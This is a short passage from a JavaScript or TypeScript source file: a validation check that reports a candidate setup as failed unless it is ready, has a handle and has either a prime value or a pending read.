     * prime is only acceptable when the candidate read is explicitly pending.
     */
    const primePending = candidateSetup?.candidateReadPending === true;

    return !candidateSetup?.ok || candidateSetup.candidateReady !== true ||
        !candidateSetup.candidateHandle || (!candidateSetup.primeHex && !primePending) ||
        candidateSetup.failureReason;
}
